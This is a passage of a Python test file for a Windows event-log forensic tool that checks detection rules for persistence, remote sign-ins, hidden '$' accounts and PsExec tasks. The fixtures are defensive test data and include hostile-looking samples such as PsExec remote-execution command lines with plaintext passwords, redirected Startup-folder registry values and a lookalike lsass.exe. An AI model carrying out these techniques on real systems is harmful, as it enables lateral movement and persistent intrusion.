        c_key = "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Explorer\\User Shell Folders\\Common Startup"
        events = [
            # Ordinary: exact Windows default paths
            reg13(0, u_key, "%USERPROFILE%\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"),
            reg13(5, c_key, "%ALLUSERSPROFILE%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"),
            reg13(10, c_key, "%ProgramData%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"),
            # Hostile: redirected or extended path
            reg13(15, u_key, "%USERPROFILE%\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\extra"),
            reg13(20, c_key, "C:\\Users\\Public\\startup"),
        ]
        got = [f for f in run_evtx_worker("Microsoft-Windows-Sysmon%4Operational.evtx", "Microsoft-Windows-Sysmon/Operational", events) if f["rule"] == "ev-sysmon-reg-persist"]
        self.assertEqual(len(got), 2, got)

    def test_sysmon_sam_trusts_only_full_path_system32_lsass(self):
        reg13 = lambda dt, img: {"id": 13, "t": self.T + dt, "provider": "Microsoft-Windows-Sysmon",
            "data": {"EventType": "SetValue", "User": "NT AUTHORITY\\SYSTEM", "Image": img,
                     "TargetObject": "HKLM\\SAM\\SAM\\Domains\\Account\\Users\\000001F5\\F", "Details": "Binary Data"}}
        events = [
            # Ordinary: real System32\lsass.exe
            reg13(0, "C:\\Windows\\System32\\lsass.exe"),
            # Hostile lookalike: another binary named lsass.exe in Temp
            reg13(5, "C:\\Users\\sam\\AppData\\Local\\Temp\\lsass.exe"),
        ]
        got = [f for f in run_evtx_worker("Microsoft-Windows-Sysmon%4Operational.evtx", "Microsoft-Windows-Sysmon/Operational", events) if f["rule"] == "ev-sysmon-reg-persist"]
        self.assertEqual(len(got), 1, got)

    def test_ev_net_outside_and_lookalikes(self):
        logon = lambda dt, user, domain, ip, ltype=3, sid="S-1-5-21-1-2-3-1001": {
            "id": 4624, "t": self.T + dt, "provider": "Microsoft-Windows-Security-Auditing",
            "data": {"TargetUserName": user, "TargetDomainName": domain, "TargetUserSid": {"type": "sid", "value": sid},
                     "LogonType": str(ltype), "IpAddress": ip, "WorkstationName": "WK01"},
        }
        fail = lambda dt, user, ip: {
            "id": 4625, "t": self.T + dt, "provider": "Microsoft-Windows-Security-Auditing",
            "data": {"TargetUserName": user, "TargetDomainName": "EXAMPLE", "LogonType": "3", "IpAddress": ip,
                     "WorkstationName": "WK01", "Status": "0xc000006d", "SubStatus": "0xc000006a"},
        }
        events = [
            # Failed sign-ins from the public address before success
            *[fail(i, "admin", "203.0.113.7") for i in range(5)],
            # Telling: two type-3 sign-ins for j.example from 203.0.113.7 -> one grouped finding
            logon(10, "j.example", "EXAMPLE", "203.0.113.7"),
            logon(20, "j.example", "EXAMPLE", "203.0.113.7"),
            # Telling: second account from same public address -> second finding
            logon(30, "admin", "EXAMPLE", "203.0.113.7", sid="S-1-5-21-1-2-3-500"),
            # Ordinary / excluded: private, loopback, ANONYMOUS LOGON, computer account, and RDP (type 10)
            logon(40, "j.example", "EXAMPLE", "10.0.0.15"),
            logon(45, "j.example", "EXAMPLE", "192.168.1.5"),
            logon(50, "j.example", "EXAMPLE", "127.0.0.1"),
            logon(55, "ANONYMOUS LOGON", "NT AUTHORITY", "203.0.113.7", sid="S-1-5-7"),
            logon(60, "WS01$", "EXAMPLE", "203.0.113.7", sid="S-1-5-21-1-2-3-1000"),
            logon(65, "j.example", "EXAMPLE", "203.0.113.7", ltype=10),
        ]
        got = run_evtx_worker("Security.evtx", "Security", events)
        net = [f for f in got if f["rule"] == "ev-net-outside"]
        self.assertEqual(len(net), 2, net)
        for f in net:
            self.assertEqual(f["weight"], 3)
            self.assertIn("5 failed sign-ins", f["detail"])
        # Type 10 RDP stays under ev-rdp-outside
        self.assertEqual(len([f for f in got if f["rule"] == "ev-rdp-outside"]), 1)

    def test_a_sign_in_over_tailscale_is_neither_from_the_internet_nor_from_inside(self):
        logon = lambda dt, user, ip, ltype=3: {
            "id": 4624, "t": self.T + dt, "provider": "Microsoft-Windows-Security-Auditing",
            "data": {"TargetUserName": user, "TargetDomainName": "EXAMPLE", "TargetUserSid": {"type": "sid", "value": "S-1-5-21-1-2-3-1001"},
                     "LogonType": str(ltype), "IpAddress": ip, "WorkstationName": "WK01"},
        }
        got = run_evtx_worker("Security.evtx", "Security", [
            # Remote Desktop comes with a network sign-in of its own: one finding.
            logon(0, "j.example", "100.101.102.103"), logon(1, "j.example", "100.101.102.103", 10),
            logon(60, "admin", "100.64.0.1"),
            logon(70, "admin", "fd7a:115c:a1e0::b901:6a7", 10),
            logon(80, "WS01$", "100.101.102.103"),  # a computer's own account
            # The addresses on either side of the range are the internet's.
            logon(90, "j.example", "100.63.255.255", 10), logon(100, "j.example", "100.128.0.1", 10),
            logon(110, "j.example", "10.0.0.15", 10),
        ])
        self.assertEqual(sorted(f["rule"] for f in got), ["ev-mesh-in"] * 3 + ["ev-rdp-in"] + ["ev-rdp-outside"] * 2)
        mesh = {f["key"]: f for f in got if f["rule"] == "ev-mesh-in"}
        # Each has the key it had when another rule told it, so a mark on it still fits.
        self.assertEqual(set(mesh), {_finding_key("ev-rdp-outside", "EXAMPLE\\j.example from 100.101.102.103"),
                                     _finding_key("ev-net-outside", "example\\admin from 100.64.0.1"),
                                     _finding_key("ev-rdp-in", "EXAMPLE\\admin from fd7a:115c:a1e0::b901:6a7")})
        self.assertEqual({f["weight"] for f in mesh.values()}, {2})

    def test_ev_net_outside_splits_above_ten_and_keeps_priority_pairs(self):
        def logon(dt, user, ip, elevated=False, sid="S-1-5-21-1-2-3-1001", include_elevated=True):
            data = {"TargetUserName": user, "TargetDomainName": "EXAMPLE", "TargetUserSid": {"type": "sid", "value": sid},
                    "LogonType": "3", "IpAddress": ip, "WorkstationName": "WK01"}
            if include_elevated:
                data["ElevatedToken"] = "%%1842" if elevated else "%%1843"
            return {"id": 4624, "t": self.T + dt, "provider": "Microsoft-Windows-Security-Auditing", "data": data}
        def fail(dt, user, ip):
            return {"id": 4625, "t": self.T + dt, "provider": "Microsoft-Windows-Security-Auditing",
                    "data": {"TargetUserName": user, "TargetDomainName": "EXAMPLE", "LogonType": "3",
                             "IpAddress": ip, "WorkstationName": "WK02", "Status": "0xc000006d", "SubStatus": "0xc000006a"}}

        # Exactly 10 ordinary pairs: no split, all stay separate weight-3 findings
        ten = [logon(i, f"user{i:03d}", f"198.51.100.{(i % 250) + 1}") for i in range(10)]
        got_ten = run_evtx_worker("Security.evtx", "Security", ten)
        self.assertEqual(len([f for f in got_ten if f["rule"] == "ev-net-outside"]), 10)
        self.assertEqual(len([f for f in got_ten if f["rule"] == "ev-net-outside-many"]), 0)

        # 300 users who each failed once (< 10 failures -> grouped) + 1 older Administrator sign-in
        events = [
            logon(0, "Administrator", "203.0.113.10", elevated=True, sid="S-1-5-21-1-2-3-500"),
            # 9 failures from one address -> still grouped (< 10)
            *[fail(10 + j, "ninefail", "203.0.113.19") for j in range(9)],
            logon(20, "ninefail", "203.0.113.19", elevated=False, sid="S-1-5-21-1-2-3-1019"),
            # 10 failures from one address -> stays separate (>= 10)
            *[fail(30 + j, "tenfail", "203.0.113.20") for j in range(10)],
            logon(45, "tenfail", "203.0.113.20", elevated=False, sid="S-1-5-21-1-2-3-1020"),
        ]
        for i in range(300):
            ip = f"198.51.{100 + (i // 200)}.{(i % 200) + 1}"
            events.append(fail(100 + i * 2, f"user{i:03d}", ip))
            events.append(logon(101 + i * 2, f"user{i:03d}", ip, elevated=False, sid=f"S-1-5-21-1-2-3-{2000 + i}"))
        got = run_evtx_worker("Security.evtx", "Security", events)
        strong = [f for f in got if f["rule"] == "ev-net-outside"]
        many = [f for f in got if f["rule"] == "ev-net-outside-many"]
        self.assertEqual(len(strong), 2, strong)
        for f in strong:
            self.assertEqual(f["weight"], 3)
        self.assertTrue(any("203.0.113.10" in f["detail"] and "with administrator rights" in f["detail"] for f in strong), strong)
        self.assertTrue(any("203.0.113.20" in f["detail"] and "10 failed sign-ins" in f["detail"] for f in strong), strong)
        self.assertEqual(len(many), 1, many)
        self.assertEqual(many[0]["weight"], 2)
        self.assertIn("301", many[0]["what"])
        self.assertIn("301 other account and address pairs", many[0]["detail"])

    def test_ev_net_outside_without_elevated_token_keeps_builtin_admin_sid_and_dollar(self):
        # Log with NO ElevatedToken field on any 4624 event
        def logon_no_elev(dt, user, ip, sid):
            return {
                "id": 4624, "t": self.T + dt, "provider": "Microsoft-Windows-Security-Auditing",
                "data": {"TargetUserName": user, "TargetDomainName": "EXAMPLE", "TargetUserSid": {"type": "sid", "value": sid},
                         "LogonType": "3", "IpAddress": ip, "WorkstationName": "WK01"},
            }
        events = [
            logon_no_elev(0, "Administrator", "203.0.113.11", "S-1-5-21-1-2-3-1999"),   # built-in by name
            logon_no_elev(5, "boss", "203.0.113.12", "S-1-5-21-1-2-3-500"),            # built-in by -500 SID (renamed)
            {"id": 4720, "t": self.T + 10, "provider": "Microsoft-Windows-Security-Auditing",
             "data": {"SubjectUserName": "admin", "SubjectDomainName": "EXAMPLE", "TargetUserName": "backup$",
                      "TargetDomainName": "EXAMPLE", "TargetSid": {"type": "sid", "value": "S-1-5-21-1-2-3-1555"}}},
            logon_no_elev(15, "backup$", "203.0.113.13", "S-1-5-21-1-2-3-1555"),       # $ user created via 4720
            *[logon_no_elev(100 + i, f"staff{i:02d}", f"198.51.100.{i + 1}", f"S-1-5-21-1-2-3-{3000 + i}") for i in range(12)],
        ]
        got = run_evtx_worker("Security.evtx", "Security", events)
        strong = [f for f in got if f["rule"] == "ev-net-outside"]
        many = [f for f in got if f["rule"] == "ev-net-outside-many"]
        self.assertEqual(len(strong), 3, strong)
        details = " | ".join(f["detail"] for f in strong)
        self.assertIn("203.0.113.11", details)
        self.assertIn("203.0.113.12", details)
        self.assertIn("203.0.113.13", details)
        self.assertEqual(len(many), 1, many)
        self.assertIn("12 other account and address pairs", many[0]["detail"])

    def test_ev_net_outside_over_200_orders_admin_then_failures_and_reports_hidden(self):
        def logon(dt, user, ip, elevated=None, sid="S-1-5-21-1-2-3-1001"):
            data = {"TargetUserName": user, "TargetDomainName": "EXAMPLE", "TargetUserSid": {"type": "sid", "value": sid},
                    "LogonType": "3", "IpAddress": ip, "WorkstationName": "WK01"}
            if elevated is not None:
                data["ElevatedToken"] = "%%1842" if elevated else "%%1843"
            return {"id": 4624, "t": self.T + dt, "provider": "Microsoft-Windows-Security-Auditing", "data": data}
        def fail(dt, user, ip):
            return {"id": 4625, "t": self.T + dt, "provider": "Microsoft-Windows-Security-Auditing",
                    "data": {"TargetUserName": user, "TargetDomainName": "EXAMPLE", "LogonType": "3",
                             "IpAddress": ip, "WorkstationName": "WK02", "Status": "0xc000006d", "SubStatus": "0xc000006a"}}

        events = [
            # Older elevated user with 0 failures
            logon(0, "elev_low", "203.0.113.1", elevated=True, sid="S-1-5-21-1-2-3-1101"),
            # Elevated user with 25 failures -> must be #1
            *[fail(10 + j, "elev_hi", "203.0.113.2") for j in range(25)],
            logon(40, "elev_hi", "203.0.113.2", elevated=True, sid="S-1-5-21-1-2-3-1102"),
            # Older built-in Administrator with no ElevatedToken -> must come before non-admin brute-force pairs
            logon(50, "Administrator", "203.0.113.3", elevated=None, sid="S-1-5-21-1-2-3-500"),
        ]
        # 202 non-admin pairs: 5 with 10 failures (dropped), 195 with 12 failures, 1 with 20, 1 with 40 (total qualifying = 205 -> 5 not shown)
        t = 100
        for i in range(202):
            ip = f"198.51.{100 + (i // 200)}.{(i % 200) + 1}"
            nfail = 10 if i < 5 else (40 if i == 201 else (20 if i == 200 else 12))
            for _ in range(nfail):
                events.append(fail(t, f"brute{i:03d}", ip))
                t += 1
            events.append(logon(t, f"brute{i:03d}", ip, elevated=False, sid=f"S-1-5-21-1-2-3-{4000 + i}"))
            t += 1
        got = run_evtx_worker("Security.evtx", "Security", events)
        strong = [f for f in got if f["rule"] == "ev-net-outside"]
        self.assertEqual(len(strong), 200)
        # Check exact top ordering: elev_hi (elevated, 25 fails), elev_low (elevated, 0 fails), Administrator (-500), then highest failures (40, 20, 12...)
        self.assertIn("203.0.113.2", strong[0]["detail"])
        self.assertIn("203.0.113.1", strong[1]["detail"])
        self.assertIn("203.0.113.3", strong[2]["detail"])
        self.assertIn("40 failed sign-ins", strong[3]["detail"])
        self.assertIn("20 failed sign-ins", strong[4]["detail"])
        self.assertIn("12 failed sign-ins", strong[-1]["detail"])
        self.assertFalse(any("10 failed sign-ins" in f["detail"] for f in strong))
        # Says how many qualifying pairs are not shown
        self.assertIn("5 more qualifying pairs are not shown", strong[0]["detail"])

    def test_ev_net_outside_catches_dollar_name_created_as_user(self):
        events = [
            # Ordinary computer account created via 4741 (not 4720) -> skipped
            {"id": 4741, "t": self.T, "provider": "Microsoft-Windows-Security-Auditing",
             "data": {"SubjectUserName": "admin", "SubjectDomainName": "EXAMPLE", "TargetUserName": "WS01$", "TargetDomainName": "EXAMPLE", "TargetSid": {"type": "sid", "value": "S-1-5-21-1-2-3-1000"}}},
            {"id": 4624, "t": self.T + 10, "provider": "Microsoft-Windows-Security-Auditing",
             "data": {"TargetUserName": "WS01$", "TargetDomainName": "EXAMPLE", "TargetUserSid": {"type": "sid", "value": "S-1-5-21-1-2-3-1000"},
                      "LogonType": "3", "IpAddress": "203.0.113.30", "WorkstationName": "WK01"}},
            # Hostile lookalike: account ending in $ created as a user account via 4720 -> flagged
            {"id": 4720, "t": self.T + 20, "provider": "Microsoft-Windows-Security-Auditing",
             "data": {"SubjectUserName": "admin", "SubjectDomainName": "EXAMPLE", "TargetUserName": "hidden$", "TargetDomainName": "EXAMPLE", "TargetSid": {"type": "sid", "value": "S-1-5-21-1-2-3-1234"}}},
            {"id": 4624, "t": self.T + 30, "provider": "Microsoft-Windows-Security-Auditing",
             "data": {"TargetUserName": "hidden$", "TargetDomainName": "EXAMPLE", "TargetUserSid": {"type": "sid", "value": "S-1-5-21-1-2-3-1234"},
                      "LogonType": "3", "IpAddress": "203.0.113.31", "WorkstationName": "WK02"}},
        ]
        got = [f for f in run_evtx_worker("Security.evtx", "Security", events) if f["rule"] == "ev-net-outside"]
        self.assertEqual(len(got), 1, got)
        self.assertEqual(got[0]["weight"], 3)
        self.assertIn("203.0.113.31", got[0]["detail"])

    def test_ev_net_outside_dollar_buffer_skips_inside_ips_and_notes_overflow(self):
        # 6,000 computer sign-ins from inside addresses before backup$ (created via 4720) -> backup$ must still be found
        inside_ips = ["10.0.0.21", "192.168.1.10", "172.16.0.5", "127.0.0.1", "::1", "::ffff:10.0.0.22"]
        events = [
            {"id": 4624, "t": self.T + i, "provider": "Microsoft-Windows-Security-Auditing",
             "data": {"TargetUserName": f"WS{i % 20:02d}$", "TargetDomainName": "EXAMPLE",
                      "TargetUserSid": {"type": "sid", "value": f"S-1-5-21-1-2-3-{1000 + (i % 20)}"},
                      "LogonType": "3", "IpAddress": inside_ips[i % len(inside_ips)], "WorkstationName": "WK01"}}
            for i in range(6000)
        ]
        # Place 4624 for backup$ before its 4720 so it specifically relies on the dollarLogons buffer
        events.append({
            "id": 4624, "t": self.T + 6000, "provider": "Microsoft-Windows-Security-Auditing",
            "data": {"TargetUserName": "backup$", "TargetDomainName": "EXAMPLE",
                     "TargetUserSid": {"type": "sid", "value": "S-1-5-21-1-2-3-1888"},
                     "LogonType": "3", "IpAddress": "203.0.113.50", "WorkstationName": "WK99"},
        })
        events.append({
            "id": 4720, "t": self.T + 6005, "provider": "Microsoft-Windows-Security-Auditing",
            "data": {"SubjectUserName": "admin", "SubjectDomainName": "EXAMPLE", "TargetUserName": "backup$",
                     "TargetDomainName": "EXAMPLE", "TargetSid": {"type": "sid", "value": "S-1-5-21-1-2-3-1888"}},
        })
        got = [f for f in run_evtx_worker("Security.evtx", "Security", events) if f["rule"] == "ev-net-outside"]
        self.assertEqual(len(got), 1, got)
        self.assertEqual(got[0]["weight"], 3)
        self.assertIn("203.0.113.50", got[0]["detail"])

        # Reaching the 5,000 limit with outside $-account sign-ins produces a clear note in evtx.read()
        script = r'''
const path = require("path"), root = process.argv[1];
global.window = {}; global.self = global;
require(path.join(root, "docs/evidence/evtx.js"));
require(path.join(root, "docs/evidence/evtx.make.js"));
const evtx = window.TRAWL_READERS.evtx(), make = window.TRAWL_MAKERS.evtx();
const T = 1773133200;
const inside = Array.from({ length: 6000 }, (_, i) => ({
  id: 4624, t: T + i, provider: "Microsoft-Windows-Security-Auditing",
  data: { TargetUserName: "WS01$", TargetDomainName: "EXAMPLE", TargetUserSid: { type: "sid", value: "S-1-5-21-1-2-3-1000" }, LogonType: "3", IpAddress: "10.0.0.21", WorkstationName: "WK01" },
}));
const outside = Array.from({ length: 5005 }, (_, i) => ({
  id: 4624, t: T + i, provider: "Microsoft-Windows-Security-Auditing",
  data: { TargetUserName: "WS01$", TargetDomainName: "EXAMPLE", TargetUserSid: { type: "sid", value: "S-1-5-21-1-2-3-1000" }, LogonType: "3", IpAddress: "203.0.113.99", WorkstationName: "WK01" },
}));
const rIn = evtx.read(make.log({ channel: "Security", computer: "FS01.example.test", events: inside }), { name: "Security.evtx" });
const rOut = evtx.read(make.log({ channel: "Security", computer: "FS01.example.test", events: outside }), { name: "Security.evtx" });
process.stdout.write(JSON.stringify({ inNotes: rIn.notes, outNotes: rOut.notes }), () => process.exit(0));
'''
        res = subprocess.run(["node", "-e", script, str(ROOT)], capture_output=True, text=True, encoding="utf-8", timeout=60)
        self.assertEqual(res.returncode, 0, res.stderr)
        notes = json.loads(res.stdout)
        self.assertEqual(notes["inNotes"], [])
        self.assertTrue(any("5,000" in n and "5 after that" in n for n in notes["outNotes"]), notes["outNotes"])

    def test_ev_task_psexec_and_password_hiding(self):
        xml = lambda cmd, args: (
            '<?xml version="1.0" encoding="UTF-16"?>'
            '<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">'
            '<RegistrationInfo><Date>2026-03-10T09:00:00</Date><Author>EXAMPLE\\admin</Author><URI>\\Job</URI></RegistrationInfo>'
            f'<Actions><Exec><Command>{cmd}</Command><Arguments>{args}</Arguments></Exec></Actions></Task>'
        )
        t4698 = lambda dt, name, cmd, args: {
            "id": 4698, "t": self.T + dt, "provider": "Microsoft-Windows-Security-Auditing",
            "data": {"SubjectUserName": "admin", "SubjectDomainName": "EXAMPLE", "TaskName": name, "TaskContent": xml(cmd, args)},
        }
        events = [
            # Telling 1: remote list + password with -p
            t4698(0, "\\RemoteRun", "C:\\Users\\admin\\Downloads\\SysinternalsSuite\\PsExec.exe",
                  "-accept-eula \\\\Desktop-001,Desktop-002 -c -d -u admin -p SuperSecret99 -realtime C:\\Temp\\run.exe"),
            # Telling 2: single IP + /p: password
            t4698(10, "\\RemoteIp", "C:\\Program Files\\Sysinternals\\PsExec64.exe",
                  "\\\\10.0.0.5 -u EXAMPLE\\admin /p:AnotherPass42 cmd.exe"),
            # Telling 3: host list file (@hosts.txt) and wildcard (\\*)
            t4698(20, "\\RemoteList", "C:\\Tools\\PsExec.exe", "@C:\\Temp\\hosts.txt -s cmd.exe"),
            t4698(30, "\\RemoteAll", "C:\\Tools\\PaExec.exe", "\\\\* -s cmd.exe"),
            # Ordinary / non-matching lookalikes: local only, localhost, loopback, UNC binary path, non-PsExec task, wrapper
            t4698(40, "\\LocalPsExec", "C:\\Tools\\PsExec.exe", "-s -i cmd.exe"),
            t4698(50, "\\Localhost", "C:\\Tools\\PsExec.exe", "\\\\localhost cmd.exe"),
            t4698(60, "\\Loopback", "C:\\Tools\\PsExec.exe", "\\\\127.0.0.1 cmd.exe"),
            t4698(70, "\\UncBinary", "C:\\Tools\\PsExec.exe", "-s \\\\fileserver\\share\\tool.exe"),
            t4698(80, "\\NormalTask", "C:\\Program Files\\Example\\update.exe", "/quiet"),
            t4698(90, "\\NotepadMention", "C:\\Windows\\System32\\notepad.exe", "C:\\Tools\\PsExec.exe \\\\Desktop-001"),
        ]
        got = run_evtx_worker("Security.evtx", "Security", events)
        px = [f for f in got if f["rule"] == "ev-task-psexec"]
        self.assertEqual(len(px), 4, px)
        for f in px:
            self.assertEqual(f["weight"], 3)
            blob = json.dumps(f)
            self.assertNotIn("SuperSecret99", blob)
            self.assertNotIn("AnotherPass42", blob)
        # Also verify links.js task XML path hides passwords and fires ev-task-psexec
        task_xml = xml("C:\\Users\\admin\\Downloads\\PsExec.exe",
                       "-accept-eula \\\\Desktop-001 -u admin -p LinkTaskSecret88 C:\\Temp\\a.exe")
        script = r'''
const path = require("path"), root = process.argv[1], xml = process.argv[2];
global.window = {}; global.self = global;
for (const n of ["patterns.js", "worker.js", "unpack.js", "hashes.js", "fieldnotes.js"]) try { require(path.join(root, "docs", n)); } catch {}
require(path.join(root, "docs/evidence/links.js"));
global.TRAWL_READ = { links: new Function("return (" + window.TRAWL_READERS.links.toString() + ")()")() };
const R = window.JEB_RULES, on = new Set(R.defaultRegions), keep = (x) => !x.region || on.has(x.region);
const rules = { ...R, patterns: R.patterns.filter(keep), detectors: R.detectors.filter(keep), folderDetectors: R.folderDetectors.filter(keep) };
const files = [{ file: new File([xml], "Job"), path: "C/Windows/System32/Tasks/Job" }];
let id = 0, loaded; const w = new Map();
const ask = (type, a) => new Promise((ok, no) => { w.set(++id, [ok, no]); global.onmessage({ data: { ...a, type, id } }); });
global.postMessage = (d) => { if (d.type === "error") throw Error(d.message); if (d.type === "done") loaded(d); if (d.id && w.has(d.id)) { const [ok, no] = w.get(d.id); w.delete(d.id); d.error ? no(Error(d.error)) : ok(d.result); } };
(async () => {
  await new Promise((ok) => { loaded = ok; window.JEB_WORKER(); global.onmessage({ data: { type: "load", files, rules, includeDeleted: false } }); });
  const got = await ask("findings", {});
  const hits = got.findings.filter((f) => f.rule === "ev-task-psexec" || f.rule === "ev-task");
  process.stdout.write(JSON.stringify(hits), () => process.exit(0));
})();
'''
        res = subprocess.run(["node", "-e", script, str(ROOT), task_xml], capture_output=True, text=True, encoding="utf-8", timeout=60)
        self.assertEqual(res.returncode, 0, res.stderr)
        link_hits = json.loads(res.stdout)
        self.assertEqual(sorted(f["rule"] for f in link_hits), ["ev-task", "ev-task-psexec"])
        self.assertNotIn("LinkTaskSecret88", json.dumps(link_hits))

    def test_defender_1116_1117_keeps_process_name_with_path(self):
        def d_ev(dt, eid, path, proc, threat="TrojanDropper:VBS/Ploty.A"):
            return {"id": eid, "t": self.T + dt, "provider": "Microsoft-Windows-Windows Defender",
                    "data": {"Threat Name": threat, "Severity Name": "Severe", "Category Name": "Trojan Dropper",
                             "Action Name": "Quarantine", "Detection User": "FS01\\sam", "Path": path, "Process Name": proc}}
        with_proc = [f for f in run_evtx_worker("Microsoft-Windows-Windows Defender%4Operational.evtx", "Microsoft-Windows-Windows Defender/Operational", [
            d_ev(0, 1116, "file:_C:\\Users\\sam\\AppData\\Local\\Temp\\drop.vbs", "C:\\Windows\\System32\\sihost.exe"),
            d_ev(5, 1117, "file:_C:\\Users\\sam\\AppData\\Local\\Temp\\drop.vbs", "C:\\Windows\\System32\\sihost.exe"),
        ]) if f["rule"] == "ev-defender-found"]
        without_proc = [f for f in run_evtx_worker("Microsoft-Windows-Windows Defender%4Operational.evtx", "Microsoft-Windows-Windows Defender/Operational", [
            d_ev(0, 1116, "file:_C:\\Users\\sam\\AppData\\Local\\Temp\\drop.vbs", ""),
        ]) if f["rule"] == "ev-defender-found"]
        self.assertEqual(len(with_proc), 1, with_proc)
        self.assertIn("by C:\\Windows\\System32\\sihost.exe", with_proc[0]["detail"])
        # Existing finding key is unchanged
        self.assertEqual(with_proc[0]["key"], without_proc[0]["key"])
        # When Path is empty or Process Name is Unknown / same as Path, do not duplicate "by ..."
        edge = [f for f in run_evtx_worker("Microsoft-Windows-Windows Defender%4Operational.evtx", "Microsoft-Windows-Windows Defender/Operational", [
            d_ev(10, 1116, "", "C:\\Windows\\System32\\powershell.exe", "VirTool:PowerShell/TestA"),
            d_ev(15, 1116, "file:_C:\\Users\\sam\\a.exe", "Unknown", "Trojan:Win32/TestB"),
            d_ev(20, 1116, "file:_C:\\Users\\sam\\b.exe", "C:\\Users\\sam\\b.exe", "Trojan:Win32/TestC"),
        ]) if f["rule"] == "ev-defender-found"]
        for f in edge:
            self.assertNotIn("by ", f["detail"])


if __name__ == "__main__":
    unittest.main()
